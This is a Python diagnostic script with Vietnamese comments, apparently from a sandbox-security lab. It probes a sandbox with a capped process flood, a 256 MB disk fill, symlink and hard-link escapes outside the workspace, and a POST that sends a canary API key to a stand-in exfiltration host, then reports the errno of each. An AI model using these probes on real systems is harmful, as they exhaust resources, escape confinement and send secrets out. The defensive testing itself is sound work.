"""Bài 3.4 — in errno/thông điệp THẬT của từng đòn, để phân loại "blocked" là chặn thật hay blocked giả.

Cùng biến môi trường với probes/probes.py: D24_OUTSIDE, D24_WORKSPACE, D24_EXFIL_URL, D24_FILL_PATH.
Có giới hạn như probe gốc: tối đa 500 process `sleep 5`, ghi tối đa 256 MB rồi xóa, link tự dọn.

python3 diag_errno.py "$LOGIX_API_KEY"
"""
import errno
import os
import subprocess
import sys
import urllib.error
import urllib.request

OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def show(name: str, e: BaseException | None, extra: str = "") -> None:
    if e is None:
        print(f"{name:18s} THÀNH CÔNG {extra}")
        return
    en = getattr(e, "errno", None)
    if isinstance(e, urllib.error.URLError) and not isinstance(e, urllib.error.HTTPError):
        en = getattr(e.reason, "errno", en)
    code = errno.errorcode.get(en, str(en)) if isinstance(en, int) and en > 0 else str(en)
    print(f"{name:18s} {type(e).__name__} errno={code}: {e} {extra}")


def fork(n: int = 500) -> None:
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        show("fork_bomb", None, f"(tạo đủ {n} process)")
    except OSError as e:
        show("fork_bomb", e, f"(dừng ở process thứ {len(procs) + 1})")
    finally:
        for p in procs:
            p.kill()
            p.wait()


def disk(mb: int = 256) -> None:
    for d in [os.environ.get("D24_FILL_PATH"), "/tmp", WORKSPACE]:
        if not d:
            continue
        path = os.path.join(d, "d24_diag_fill.bin")
        written = 0
        try:
            with open(path, "wb") as f:
                for _ in range(mb):
                    f.write(os.urandom(1 << 20))
                    f.flush()
                    written += 1
            show("disk_fill", None, f"(ghi đủ {mb} MB vào {d})")
            return
        except OSError as e:
            show("disk_fill", e, f"(ở {d}, đã ghi {written} MB)")
            if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):
                return
        finally:
            if os.path.isfile(path):
                os.remove(path)


def through(name: str, make_link) -> None:
    link = os.path.join(WORKSPACE, f"d24_diag_{name}")
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("")
        show(name, None)
    except OSError as e:
        show(name, e)
    finally:
        if os.path.lexists(link):
            os.remove(link)


def exfil(canary: str) -> None:
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        show("exfiltration", None, f"(tới {EXFIL_URL})")
    except OSError as e:
        show("exfiltration", e, f"(tới {EXFIL_URL})")


def env_secret(canary: str) -> None:
    hits = sorted(k for k, v in os.environ.items() if canary in v)
    print(f"{'env_secret':18s} " + (f"THÀNH CÔNG: canary nằm trong {hits}" if hits
                                    else "không biến môi trường nào chứa canary"))


if __name__ == "__main__":
    c = sys.argv[1] if len(sys.argv) > 1 else ""
    fork(); disk()
    through("symlink", os.symlink); through("hard_link", os.link)
    exfil(c); env_secret(c)
